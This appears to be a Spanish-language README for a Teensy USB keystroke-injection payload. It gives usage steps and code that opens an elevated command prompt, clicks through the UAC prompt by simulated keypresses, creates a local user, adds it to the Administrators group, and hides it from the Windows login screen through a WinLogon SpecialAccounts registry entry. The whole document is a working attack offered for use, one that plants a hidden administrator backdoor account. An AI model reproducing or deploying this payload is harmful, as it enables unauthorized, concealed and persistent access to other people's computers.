##¿Qué hace?
1. Agrega un nuevo usuario.
1. Agrega el usuario al grupo de administradores.
1. Agregar el usuario a la lista de cuentas especiales

##Créditos:
* Plantilla Base: [H3LL0WORLD](https://www.facebook.com/HolaMundo.YT/)
* Payload(s): [H3LL0WORLD](https://www.facebook.com/HolaMundo.YT/)

##Uso
1. Poner el código en la función payload al final de la [plantilla base](https://github.com/H3LL0WORLD/Teensy-Plantilla-Base).
1. Modificar variables 'USER' y 'PASS' con el nombre de usuario y la contraseña respectivamente

```
String USER = "HELLOWORLD";
String PASS = "12345678";

// Delay promedio en milisegundos
int ds = 750;

// Abrir cmd como Admin
GUI(R);
delay(ds);
Escribir("powershell Start-Process cmd -Verb runAs");
delay(ds*2);
Izq();
Enter();
delay(ds*3);

// Agregar usuario
Escribir("Net User " + USER + " " + PASS + " /ADD");
// Agregar el usuario al grupo de administradores (el nombre del grupo puede variar dependiendo del idioma del sistema)
Escribir("Net LocalGroup Administradores " + USER + " /ADD");
// Agregar el usuario a la lista de cuentas especiales
Escribir("reg add \"HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\WinLogon\\SpecialAccounts\\UserList\" /v " + USER + " /t REG_DWORD /d 0 /f");

// Salir
Escribir("exit");
```
